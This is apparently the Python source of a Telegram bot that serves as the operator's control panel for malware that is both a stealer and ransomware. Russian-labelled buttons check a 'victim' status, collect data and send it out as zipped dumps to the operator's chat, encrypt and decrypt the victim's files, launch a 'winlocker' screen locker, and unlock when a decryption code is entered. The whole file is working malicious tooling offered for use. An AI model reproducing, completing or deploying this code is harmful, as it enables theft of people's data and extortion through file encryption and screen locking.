# bot.py
import asyncio
from aiogram import Bot, Dispatcher, types
from aiogram.filters import Command
from aiogram.types import ReplyKeyboardMarkup, KeyboardButton
from config import BOT_TOKEN, ADMIN_ID
import collector
import encryption
import sender
import key_store

bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

MAIN_KB = ReplyKeyboardMarkup(
    keyboard=[
        [KeyboardButton(text="📊 Статус жертвы")],
        [KeyboardButton(text="📦 Собрать сейчас")],
        [KeyboardButton(text="🔐 Зашифровать логи")],
        [KeyboardButton(text="⏱ Интервал"), KeyboardButton(text="🗂 Топик")],
        [KeyboardButton(text="🧹 Очистить")],
        [KeyboardButton(text="🛑 Стоп сбор")],
        [KeyboardButton(text="▶️ Старт сбор")],
        [KeyboardButton(text="🔒 Зашифровать ФАЙЛЫ")],
        [KeyboardButton(text="🔓 Расшифровать ФАЙЛЫ")],
        [KeyboardButton(text="💀 Винлокер")],
        [KeyboardButton(text="🔑 Пароль")],
    ],
    resize_keyboard=True,
    one_time_keyboard=False,
    input_field_placeholder="команда..."
)


def is_admin(msg: types.Message) -> bool:
    return msg.from_user and msg.from_user.id == ADMIN_ID


@dp.message(Command("start"))
async def cmd_start(msg: types.Message):
    if not is_admin(msg):
        return
    code = key_store.get_code()
    await msg.answer(
        f"stealer online. код дешифровки: {code}",
        reply_markup=MAIN_KB
    )


@dp.message(lambda m: m.text == "📊 Статус жертвы")
async def btn_status(msg: types.Message):
    if not is_admin(msg):
        return
    await msg.answer(collector.status(), reply_markup=MAIN_KB)


@dp.message(lambda m: m.text == "📦 Собрать сейчас")
async def btn_collect(msg: types.Message):
    if not is_admin(msg):
        return
    await msg.answer("сбор...", reply_markup=MAIN_KB)
    data = collector.collect_all()
    if collector._state["encrypt"]:
        data = encryption.encrypt(data)
    await sender.send_zip(bot, msg.chat.id, data, "dump")


@dp.message(lambda m: m.text == "🔐 Зашифровать логи")
async def btn_encrypt(msg: types.Message):
    if not is_admin(msg):
        return
    collector.set_encrypt(True)
    await msg.answer("шифрование вкл", reply_markup=MAIN_KB)


@dp.message(lambda m: m.text == "⏱ Интервал")
async def btn_interval(msg: types.Message):
    if not is_admin(msg):
        return
    await msg.answer(
        f"текущий: {collector._state['interval']} мин. напиши число:",
        reply_markup=MAIN_KB
    )


@dp.message(lambda m: m.text == "🗂 Топик")
async def btn_topic(msg: types.Message):
    if not is_admin(msg):
        return
    await msg.answer("напиши id топика:", reply_markup=MAIN_KB)


@dp.message(lambda m: m.text == "🧹 Очистить")
async def btn_clean(msg: types.Message):
    if not is_admin(msg):
        return
    collector.clear_logs()
    await msg.answer("логи очищены", reply_markup=MAIN_KB)


@dp.message(lambda m: m.text == "🛑 Стоп сбор")
async def btn_stop(msg: types.Message):
    if not is_admin(msg):
        return
    collector.set_running(False)
    await msg.answer("стоп", reply_markup=MAIN_KB)


@dp.message(lambda m: m.text == "▶️ Старт сбор")
async def btn_start(msg: types.Message):
    if not is_admin(msg):
        return
    collector.set_running(True)
    await msg.answer("старт", reply_markup=MAIN_KB)


@dp.message(lambda m: m.text == "🔒 Зашифровать ФАЙЛЫ")
async def btn_lock_files(msg: types.Message):
    if not is_admin(msg):
        return
    await msg.answer("шифрую файлы...", reply_markup=MAIN_KB)
    n = collector.lock_files()
    await msg.answer(f"зашифровано: {n} файлов", reply_markup=MAIN_KB)


@dp.message(lambda m: m.text == "🔓 Расшифровать ФАЙЛЫ")
async def btn_unlock_files(msg: types.Message):
    if not is_admin(msg):
        return
    await msg.answer("расшифровываю...", reply_markup=MAIN_KB)
    n = collector.unlock_files()
    await msg.answer(f"расшифровано: {n} файлов", reply_markup=MAIN_KB)


@dp.message(lambda m: m.text == "💀 Винлокер")
async def btn_winlocker(msg: types.Message):
    if not is_admin(msg):
        return
    await msg.answer("запускаю винлокер...", reply_markup=MAIN_KB)
    collector.start_winlocker()


@dp.message(lambda m: m.text == "🔑 Пароль")
async def btn_password(msg: types.Message):
    if not is_admin(msg):
        return
    await msg.answer("напиши код доступа:", reply_markup=MAIN_KB)


@dp.message()
async def text_handler(msg: types.Message):
    if not is_admin(msg):
        return
    t = (msg.text or "").strip()
    if t == key_store.get_code():
        import winlocker
        winlocker.unlock()
        n = collector.unlock_files()
        await msg.answer(f"код принят. расшифровано: {n}", reply_markup=MAIN_KB)
        return
    if t.isdigit():
        collector.set_interval(int(t))
        await msg.answer(f"интервал: {t}", reply_markup=MAIN_KB)
    else:
        collector.set_topic(t)
        await msg.answer(f"топик: {t}", reply_markup=MAIN_KB)


async def start_bot():
    await dp.start_polling(bot)
